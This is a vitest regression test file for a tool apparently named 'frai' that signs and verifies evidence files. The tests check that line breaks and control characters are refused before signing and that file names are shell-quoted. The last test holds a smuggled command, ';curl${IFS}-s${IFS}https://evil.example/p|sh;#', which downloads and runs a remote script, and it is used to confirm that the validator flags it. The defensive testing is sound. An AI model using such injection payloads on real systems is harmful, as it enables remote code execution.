/**
 * Regressions from the code review of the validator fixes: each test is one finding.
 */
import { execFileSync, spawn } from 'node:child_process';
import { generateKeyPairSync } from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { afterAll, describe, expect, it } from 'vitest';
import { checkPermit, createPermit, evidenceText, keyIdForPrivateKey, readmeLines, report, reserveRuns, runDemo, runsUsed, sealEvidence, shellArg, signManifest, verifyEvidence } from '../src/index.js';
import { readmeMatches } from '../src/format.js';

const here = path.dirname(fileURLToPath(import.meta.url));
const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'frai-fix-review-'));
afterAll(() => fs.rmSync(tmp, { recursive: true, force: true }));
const fixture = (n) => JSON.parse(fs.readFileSync(path.join(here, '..', 'fixtures', n), 'utf8'));
const pem = () => generateKeyPairSync('ed25519').privateKey.export({ type: 'pkcs8', format: 'pem' }).toString();
const ESC = /\u001b/;
const failing = (v) => v.checks.filter((c) => c.ok === false).map((c) => `${c.text} ${c.detail ?? ''}`);
const resigned = (mutate) => {
  const env = fixture('self-tested.frai');
  const m = structuredClone(env.manifest);
  mutate(m);
  const key = pem();
  m.key_id = keyIdForPrivateKey(key);
  const s = signManifest(m, key);
  return { ...env, ...s, manifest: m };
};
const check = (env) => verifyEvidence({ bytes: Buffer.from(JSON.stringify(env)), fraiKeys: { doc: { keys: [] }, source: 'none' } });

describe('#3 seal never signs what verify refuses', () => {
  const base = () => {
    const env = fixture('self-tested.frai');
    return { env };
  };
  it('a build with a line break is refused before signing', async () => {
    const { env } = base();
    // sealEvidence needs results and runs; rebuild them from the fixture's manifest.
    const results = env.manifest.packs.map((p) => ({ ...p, permit: env.manifest.permit, target: env.manifest.target }));
    await expect(sealEvidence({ results, runs: env.disclosed_runs, privatePem: pem(), issuer: { name: 'Ana Developer' }, tool: { name: 't' }, build: '1.0\n  ✓ All checks pass' })).rejects.toThrow(/nothing was signed: .*manifest\.target\.build has \\n/);
  });
  it('a permit edited to hold a control character is refused up front', () => {
    const permit = createPermit({ agent_url: 'http://127.0.0.1:4999', sandbox: 'qa', owner: 'Ana', authorised: true, budget: 10 });
    permit.target.sandbox = 'qa\u001b[8m';
    permit.authorised_by.statement = 'ok\nfake line';
    let err;
    try {
      checkPermit(permit, { plannedRuns: 2 });
    } catch (e) {
      err = e;
    }
    expect(err?.name).toBe('PermitError');
    expect(err.reasons.join('\n')).toMatch(/sandbox holds control characters \(\\x1b\)/);
    expect(err.reasons.join('\n')).toMatch(/statement holds control characters \(\\n\)/);
  });
});

describe('#4 frai demo --out <dir> runs again', () => {
  it('a second demo into the same folder is not refused for budget', async () => {
    const out = path.join(tmp, 'demo-out');
    const quiet = () => {};
    const a = await runDemo({ runsPerArm: 2, seed: 7, outDir: out, log: quiet });
    const b = await runDemo({ runsPerArm: 2, seed: 7, outDir: out, log: quiet });
    expect(a.results.map((r) => r.rule.sha256)).toEqual(b.results.map((r) => r.rule.sha256));
    expect(fs.existsSync(path.join(out, 'usage.json'))).toBe(false);
  }, 60000);
});

describe('#7 the _readme re-check line is one shell word', () => {
  const env = fixture('self-tested.frai');
  it('quotes a file name with a space, and the quoted note is not flagged', () => {
    expect(shellArg('my evidence.frai')).toBe("'my evidence.frai'");
    const lines = readmeLines(env, { fileName: 'my evidence.frai' });
    expect(lines.join('\n')).toContain("npx frai verify 'my evidence.frai' --expect-key");
    expect(readmeMatches(env, lines)).toBe(true);
    expect(JSON.parse(evidenceText(env, { fileName: 'a b.frai' }))._readme.join('\n')).toContain("'a b.frai'");
  });
  it('a note whose file name slot hides a shell command is flagged', () => {
    const lines = readmeLines(env, { fileName: 'x.frai' }).map((l) => l.replace('verify x.frai', 'verify x.frai;curl${IFS}-s${IFS}https://evil.example/p|sh;#'));
    expect(readmeMatches(env, lines)).toBe(false);
  });
});
